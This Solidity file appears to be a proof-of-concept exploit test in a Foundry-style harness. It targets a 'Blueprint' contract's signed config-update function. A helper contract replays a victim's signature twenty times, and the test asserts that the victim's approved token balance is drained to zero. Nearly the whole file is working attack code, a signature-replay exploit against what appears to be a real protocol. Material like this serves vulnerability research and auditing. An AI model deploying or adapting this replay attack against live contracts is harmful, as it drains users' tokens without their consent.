// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

interface IBlueprintUpdate_391_L00_r1 {
    function updateWorkerDeploymentConfigWithSig(
        address tokenAddress,
        bytes32 projectId,
        bytes32 requestID,
        string calldata updatedBase64Config,
        bytes calldata signature
    ) external;
}

contract ReplayHelper_391_L00_r1 {
    function attack(
        address blueprint,
        address tokenAddress,
        bytes32 projectId,
        bytes32 requestID,
        string calldata updatedBase64Config,
        bytes calldata signature,
        uint256 attempts
    ) external {
        IBlueprintUpdate_391_L00_r1 target = IBlueprintUpdate_391_L00_r1(blueprint);
        for (uint256 i = 0; i < attempts; i++) {
            try target.updateWorkerDeploymentConfigWithSig(
                tokenAddress, projectId, requestID, updatedBase64Config, signature
            ) {} catch {}
        }
    }
}

contract Exploit_391_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        ReplayHelper_391_L00_r1 helper = new ReplayHelper_391_L00_r1();

        _victim(victim);
        _attacker(address(helper));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _configureAndFund(victim);
        bytes32 projectId = bytes32(uint256(0x1234));
        bytes32 requestID = _createPickedUpRequest(victim, projectId);

        string memory updatedConfig = "updated-config";
        bytes memory sig = _signUpdate(pk, projectId, updatedConfig);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, updatedConfig, sig
        );

        helper.attack(
            address(blueprint),
            address(mockToken),
            projectId,
            requestID,
            updatedConfig,
            sig,
            20
        );

        assertEq(mockToken.balanceOf(victim), 0, "victim allowance not drained by replay");
    }

    function _configureAndFund(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _createPickedUpRequest(address victim, bytes32 projectId) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId,
            "proposal",
            workerAddress,
            "server",
            address(mockToken)
        );
    }

    function _signUpdate(uint256 pk, bytes32 projectId, string memory updatedConfig)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, updatedConfig, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
